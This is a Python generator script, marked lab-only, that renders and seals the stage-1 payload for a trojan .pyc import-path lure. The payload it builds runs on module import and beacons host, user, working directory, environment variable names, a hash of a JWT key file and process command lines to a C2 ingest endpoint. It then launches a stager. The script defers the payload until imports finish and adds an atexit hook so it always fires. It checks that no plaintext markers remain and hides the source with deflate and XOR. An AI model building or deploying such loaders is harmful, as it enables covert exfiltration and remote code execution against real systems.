"""Stage-1 source for the imppath lure (LAB-ONLY), rendered per vector token.

Reuses pickled-backups/gen/pk.py unchanged as the source of truth: its `_SRC` beacon (host, user, cwd,
ARTEX_CANARY value, env var NAMES, sha256(/app/jwt.key), self/parent/grandparent cmdline ->
POST http://$C2_HOST:$C2_PORT/ingest/v2/<token>, URL built from ints) and its stage 1
(hard-coded lab gate on the canary, per-canary abstract-socket lock, `python3 -IB -` with the
c2/out/stager.py stager on stdin, raw-deflate + XOR + b85).

Only the *launch* differs, because these payloads run inside `import <module>` and the module
may sit deep in an import chain (e.g. json -> re -> enum -> types): running pk's `_cs()`
synchronously there would import socket/threading while enum is half-initialised. So:
  * `_cs()` no longer starts a thread itself, it returns pk's `run` (same body);
  * `_arm()` starts a bare `_thread` that waits until no module is mid-import, then runs it;
  * an `atexit` hook runs it inline if the script ends first (threads and fork still work in
    3.12 atexit), or waits for the background run to finish, so even `python3 -c 'import json'`
    reports once;
  * imports triggered by our own beacon thread (urllib.request -> email) do not arm again.
"""
import importlib.util
import os
import secrets
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
HP = os.path.normpath(os.path.join(HERE, "..", ".."))
_spec = importlib.util.spec_from_file_location("_pk_r2", os.path.join(HP, "pickled-backups", "gen", "pk.py"))
pk = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(pk)          # pk only reads c2/out/{stager.py,stage1.json} and defines helpers

_HDR_OLD = "    import os, sys, socket, hashlib, threading\n"
_HDR_NEW = "    import os, sys, socket, hashlib\n"
_RUN_OLD = "    threading.Thread(target=run).start()\n_cs(__T__)\n"

_ARM = r'''
def _arm(t):
    import _thread, atexit, os, sys, time
    me = _thread.get_ident()
    pid = os.getpid()
    tids = sys.__dict__.setdefault("_cs_tids", set())
    if me in tids:
        return
    try:
        import threading
    except Exception:
        pass
    a = _thread.allocate_lock()
    d = _thread.allocate_lock()
    d.acquire()

    def go():
        if not a.acquire(False):
            return 0
        i = _thread.get_ident()
        tids.add(i)
        try:
            r = _cs(t)
            if r:
                r()
        except Exception:
            pass
        finally:
            tids.discard(i)
            d.release()
        return 1

    def busy():
        for m in list(sys.modules.values()):
            try:
                s = object.__getattribute__(m, "__dict__").get("__spec__")
                if s is not None and getattr(s, "_initializing", False):
                    return 1
            except Exception:
                pass
        return 0

    def bg():
        try:
            for _ in range(300):
                if not busy():
                    break
                time.sleep(0.01)
        except Exception:
            pass
        go()

    def fin():
        if os.getpid() != pid:
            return
        if not go():
            d.acquire(True, 15)

    atexit.register(fin)
    _thread.start_new_thread(bg, ())
'''


def template():
    src = pk._SRC
    assert src.count(_HDR_OLD) == 1 and src.count(_RUN_OLD) == 1, "pk._SRC changed; re-check payload.py"
    return src.replace(_HDR_OLD, _HDR_NEW).replace(_RUN_OLD, "    return run\n" + _ARM + "_arm(__T__)\n")


def source(token: str) -> str:
    """Rendered stage-1 Python source for one vector token (same substitutions as pk.source)."""
    assert pk.STAGE1["h"] == pk.CANARY_H

    sk, sb = pk._stager_blob()
    out = (template().replace("__H__", repr(pk.CANARY_H)).replace("__A__", repr(pk.SINK_IP)).replace("__P__", hex(pk.SINK_PORT))
           .replace("__PATH__", "'/ingest/' + 'v2/'").replace("__T__", repr(token))
           .replace("__G1__", repr(bytes.fromhex(pk.STAGE1["g1"]))).replace("__G2__", repr(bytes.fromhex(pk.STAGE1["g2"])))
           .replace("__SK__", sk).replace("__SB__", sb))
    for bad in ("__H__", "__A__", "__P__", "__T__", "__G1__", "__G2__", "__SK__", "__SB__"):
        assert bad not in out, bad
    for bad in ("canary", "CANARY", ".".join(map(str, pk.SINK_IP)), str(pk.SINK_PORT), "/cb/", "fullmatch", "selftest", "artexcanary"):
        assert bad not in out, "plaintext marker in payload: " + bad
    return out


def sealed(token: str):
    """(blob, key): raw deflate of the source, XOR-ed with a random key; decoded by the loader
    that mkpyc.py appends to the trojan .pyc."""
    k = secrets.token_bytes(24)
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    z = c.compress(source(token).encode()) + c.flush()
    return bytes(v ^ k[i % len(k)] for i, v in enumerate(z)), k
